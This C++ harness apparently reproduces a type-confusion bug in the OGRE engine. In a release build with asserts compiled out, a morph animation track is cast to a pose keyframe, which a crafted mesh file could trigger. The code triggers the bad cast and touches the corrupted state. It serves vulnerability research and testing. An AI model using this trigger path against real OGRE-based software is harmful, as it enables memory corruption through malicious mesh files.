// Harness for ogre-0009 route 3: VertexMorphKeyFrame allocated in
// VertexAnimationTrack::createKeyFrameImpl (VAT_MORPH) reaches the
// static_cast to VertexPoseKeyFrame in createVertexPoseKeyFrame (line 710)
// when the track type is VAT_MORPH and OGRE_ASSERT_MODE=0 compiles the
// OgreAssert guard out in a release (NDEBUG) build.
// Mirrors MeshSerializerImpl::readPoseKeyFrame -> createVertexPoseKeyFrame
// on a track declared VAT_MORPH by an untrusted mesh file.
#include "OgreRoot.h"
#include "OgreAnimation.h"
#include "OgreAnimationTrack.h"
#include "OgreKeyFrame.h"
#include <cstdio>

int main()
{
    Ogre::Animation anim("test", 10.0f);
    // Track type taken from the mesh file header (attacker-controlled uint16)
    Ogre::VertexAnimationTrack* track =
        OGRE_NEW Ogre::VertexAnimationTrack(&anim, 0, Ogre::VAT_MORPH);
    printf("track type = %d (VAT_MORPH=%d VAT_POSE=%d)\n",
           (int)track->getAnimationType(), (int)Ogre::VAT_MORPH, (int)Ogre::VAT_POSE);
    // Same call as MeshSerializerImpl::readPoseKeyFrame on a morph track
    Ogre::VertexPoseKeyFrame* kf = track->createVertexPoseKeyFrame(0.0f);
    printf("no sanitizer report: got keyframe %p\n", (void*)kf);
    // Touch pose-specific state to demonstrate corruption
    kf->getPoseReferences();
    printf("survived getPoseReferences\n");
    return 0;
}
